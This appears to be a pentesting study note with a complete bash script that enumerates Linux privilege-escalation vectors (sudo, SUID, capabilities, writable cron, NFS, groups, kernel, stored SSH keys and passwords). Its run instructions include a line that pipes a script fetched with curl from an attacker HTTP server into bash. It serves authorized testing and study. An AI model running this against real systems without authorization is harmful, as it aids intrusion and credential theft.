# Linux Privilege Escalation Enumeration

A single, dependency-free **bash** script that automates the discovery half of Linux privilege escalation — a mini-LinPEAS you can paste into any shell. It walks the vectors this module teaches (sudo, SUID/SGID, capabilities, cron/timers, writable `$PATH`, NFS, container groups, kernel version, stored credentials) and prints a `[+]` for each finding with a pointer to the technique note that exploits it. It needs only coreutils and `find`, so it runs on minimal or offline hosts where you cannot fetch [LinPEAS/LinEnum](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md).

> **Note:** enumeration is noisy and touches the whole filesystem. Run only against a host you own or are authorized to test. Redirect to a file (`./linpe-enum.sh | tee enum.txt`) to review offline.

## The script

Save as `linpe-enum.sh`, `chmod +x`, and run. Each check is a function, so you can call one at a time in a restricted shell.

```bash
#!/usr/bin/env bash
# linpe-enum.sh - dependency-free Linux privilege-escalation enumeration.
# Authorized testing only.

g(){ printf '\033[32m[+] %s\033[0m\n' "$*"; }   # finding
b(){ printf '\033[90m[-] %s\033[0m\n' "$*"; }   # nothing
h(){ printf '\n\033[36m==== %s ====\033[0m\n' "$*"; }

ctx(){ h "Context"; id; echo "kernel: $(uname -r)"; [ -r /etc/os-release ] && . /etc/os-release && echo "distro: $PRETTY_NAME"; }

sudo_check(){ h "sudo  ->  [[Sudo-Privilege-Escalation]]"
  sudo -n -l 2>/dev/null | grep -qi 'may run' && { g "sudo -l returned rules (check GTFOBins, env_keep, NOPASSWD):"; sudo -n -l 2>/dev/null; } || b "no passwordless sudo (try 'sudo -l' with a password)"
  v=$(sudo --version 2>/dev/null | head -1); echo "  version: $v  -> compare vs [[Sudo-Version-and-Policy-Bypasses]] / [[Baron-Samedit-CVE-2021-3156]]"; }

suid_check(){ h "SUID / SGID  ->  [[SUID-Privilege-Escalation]] (check GTFOBins)"
  find / -perm -4000 -type f 2>/dev/null | while read -r f; do g "SUID: $f"; done
  find / -perm -2000 -type f 2>/dev/null | grep -vE '^/(proc|sys)' | while read -r f; do b "SGID: $f"; done; }

cap_check(){ h "Capabilities  ->  [[Linux-Capabilities]]"
  command -v getcap >/dev/null && getcap -r / 2>/dev/null | while read -r l; do
    echo "$l" | grep -qiE 'setuid|dac_override|dac_read_search|sys_admin|sys_ptrace' && g "DANGEROUS cap: $l" || b "cap: $l"; done || b "getcap not available"; }

writable_check(){ h "Writable \$PATH / cron / units  ->  [[Cron-(Path)]] / [[Systemd-and-Systemd-Timers]]"
  IFS=: read -ra P <<< "$PATH"; for d in "${P[@]}"; do [ -w "$d" ] && g "writable \$PATH dir: $d (PATH hijack)"; done
  for c in /etc/crontab /etc/cron.d/* /etc/cron.{hourly,daily,weekly,monthly}/*; do [ -w "$c" ] 2>/dev/null && g "writable cron: $c -> [[Cron-(File-Overwrite)]]"; done
  find /etc/systemd/system /lib/systemd/system -writable 2>/dev/null | while read -r u; do g "writable systemd unit: $u"; done; }

world_check(){ h "World-writable & critical files  ->  [[Critical-Linux-System-File-Permissions]]"
  [ -w /etc/passwd ] && g "/etc/passwd is WRITABLE -> add a root user"
  [ -w /etc/shadow ] && g "/etc/shadow is WRITABLE"
  find / -perm -0002 -type f 2>/dev/null | grep -vE '^/(proc|sys|dev)' | head -20 | while read -r f; do b "world-writable: $f"; done; }

nfs_check(){ h "NFS exports  ->  [[NFS-Root-Squashing]]"
  { cat /etc/exports 2>/dev/null; showmount -e localhost 2>/dev/null; } | grep -qi no_root_squash && g "no_root_squash export present -> mount and drop a SUID root binary" || b "no no_root_squash export found"; }

group_check(){ h "Dangerous group membership"
  id | grep -qw docker && g "in 'docker' group -> [[Container-and-Docker-Escape]]"
  id | grep -qwE 'lxd|lxc' && g "in 'lxd/lxc' group -> [[LXD-LXC-Group-Privilege-Escalation]]"
  id | grep -qw disk && g "in 'disk' group -> raw device access to read the filesystem"; }

kernel_check(){ h "Kernel  ->  [[Linux-System-&-Kernel-Enumeration-Commands]]"
  k=$(uname -r); g "kernel $k -> feed to linux-exploit-suggester-2; check DirtyPipe [[DirtyPipe-CVE-2022-0847]], OverlayFS [[OverlayFS-Privilege-Escalation]], DirtyCow"
  [ -r /proc/sys/kernel/unprivileged_userns_clone ] && [ "$(cat /proc/sys/kernel/unprivileged_userns_clone)" = 1 ] && g "unprivileged user namespaces ENABLED -> [[Namespace-and-Unshare-Escape]]"; }

creds_check(){ h "Stored credentials  ->  [[Password-Mining]]"
  find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null | head | while read -r k; do g "SSH key: $k -> [[SSH-Keys-and-Configuration]]"; done
  grep -rIl --include=*.{conf,cnf,ini,yml,yaml,env,php} -iE 'pass(word)?\s*=' /etc /var/www /opt /home 2>/dev/null | head | while read -r f; do g "possible creds in: $f -> [[Configuration-Files]]"; done
  ls -la ~/.bash_history ~/.mysql_history 2>/dev/null | grep -q . && b "check shell/history files -> [[History-and-Logs]]"; }

proc_check(){ h "Root processes  ->  [[pspy-unprivileged-Linux-process-snooping]]"; ps -eo user,pid,cmd | awk '$1=="root"' | grep -vE '\[' | head -20; echo "  (run pspy to catch scheduled/short-lived root jobs)"; }

main(){ ctx; sudo_check; suid_check; cap_check; writable_check; world_check; nfs_check; group_check; kernel_check; creds_check; proc_check
  printf '\n\033[33m[*] Done. Follow each [+] into its technique note.\033[0m\n'; }
main "$@"
```

## Run it

```bash
# fetch and run from an attacker HTTP server, entirely in a pipe
curl -s http://10.10.14.7/linpe-enum.sh | bash

# or copy over and run, saving output
chmod +x linpe-enum.sh && ./linpe-enum.sh | tee /tmp/enum.txt
```

## Reading the output

Every green `[+]` is a candidate escalation path; the note named after the arrow tells you how to exploit it. Work the fastest first — a `sudo -l` entry, a GTFOBins SUID, or a `cap_setuid` binary usually beats a kernel exploit. This script is discovery only; exploitation lives in the linked notes, the tool-driven alternative in [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md), and the full method in the [module MOC](README.md). Cross-check borderline findings by hand.

## Related
- [Linux Privilege Escalation](README.md) — module MOC / methodology this automates
- [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — LinPEAS/LinEnum/pspy when you can drop tooling
- [Linux Hardening](Linux-Hardening.md) — verify a hardened host lights up no findings
- [SUID Privilege Escalation](Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md) · [Sudo Privilege Escalation](SUDO-Privilege-Escalation/Sudo-Privilege-Escalation.md) · [Cron Jobs and Systemd Timers](Cron-Jobs-and-Systemd-Timers/Cron-Jobs-and-Systemd-Timers.md) · [Password Mining](Password-Mining/Password-Mining.md) — the vectors it discovers
